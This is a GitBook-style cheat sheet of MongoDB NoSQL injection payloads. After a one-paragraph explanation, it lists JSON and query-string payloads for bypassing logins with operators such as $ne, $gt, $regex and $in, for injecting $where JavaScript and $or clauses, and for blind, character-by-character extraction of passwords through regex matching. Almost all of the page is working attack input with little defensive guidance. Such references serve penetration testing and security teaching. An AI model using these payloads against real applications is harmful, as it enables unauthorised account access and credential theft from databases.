---
title: "NoSQL Injection Cheat Sheet: MongoDB Operators and Auth Bypass"
description: >-
  MongoDB NoSQL injection payloads for authentication bypass, query operators, regex matching and blind extraction through application responses.
icon: leaf
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# NoSQL Injection

## NoSQL Injection — MongoDB Query Shapes

{% hint style="info" %}
**What is NoSQL Injection?**

NoSQL injection occurs when input changes a datastore query's structure or expression. MongoDB operator injection often depends on an application accepting an object where it expected a scalar string. JSON decoding, form parsers, ODM casting, and explicit field validation determine whether a payload reaches the database as an operator.
{% endhint %}

<details open>

<summary>MongoDB Auth Bypass</summary>

{% code title="Not-equal operator bypass (JSON)" overflow="wrap" %}
```json
{"username": {"$ne": ""}, "password": {"$ne": ""}}
```
{% endcode %}

{% code title="Not-equal via query params" overflow="wrap" %}
```text
username[$ne]=&password[$ne]=
```
{% endcode %}

{% code title="Greater-than operator bypass" overflow="wrap" %}
```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```
{% endcode %}

{% code title="Regex match-all bypass" overflow="wrap" %}
```text
username[$regex]=.*&password[$regex]=.*
```
{% endcode %}

{% code title="$in operator with common usernames" overflow="wrap" %}
```json
{"username": {"$in": ["admin", "root"]}, "password": {"$ne": ""}}
```
{% endcode %}

{% code title="$exists check bypass" overflow="wrap" %}
```json
{"username": "admin", "password": {"$exists": true}}
```
{% endcode %}

</details>

<details open>

<summary>Operator Injection</summary>

{% code title="$where JavaScript injection" overflow="wrap" %}
```json
{"$where": "this.username == 'admin'"}
```
{% endcode %}

{% code title="$where always-true function" overflow="wrap" %}
```json
{"$where": "function() { return true; }"}
```
{% endcode %}

{% code title="Regex prefix matching" overflow="wrap" %}
```json
{"username": {"$regex": "^adm"}}
```
{% endcode %}

{% code title="Range query manipulation" overflow="wrap" %}
```json
{"price": {"$gt": 0, "$lt": 1}}
```
{% endcode %}

{% code title="$or operator for multiple users" overflow="wrap" %}
```json
{"$or": [{"username": "admin"}, {"username": "root"}]}
```
{% endcode %}

</details>

<details open>

<summary>Blind Extraction</summary>

{% code title="Extract password char-by-char (a)" overflow="wrap" %}
```text
username=admin&password[$regex]=^a
```
{% endcode %}

{% code title="Extract password prefix (ab...)" overflow="wrap" %}
```text
username=admin&password[$regex]=^ab
```
{% endcode %}

{% code title="Determine password length" overflow="wrap" %}
```json
{"username": "admin", "password": {"$regex": "^.{8}$"}}
```
{% endcode %}

{% code title="Find usernames by length" overflow="wrap" %}
```json
{"username": {"$regex": "^.{0,5}$"}}
```
{% endcode %}

</details>
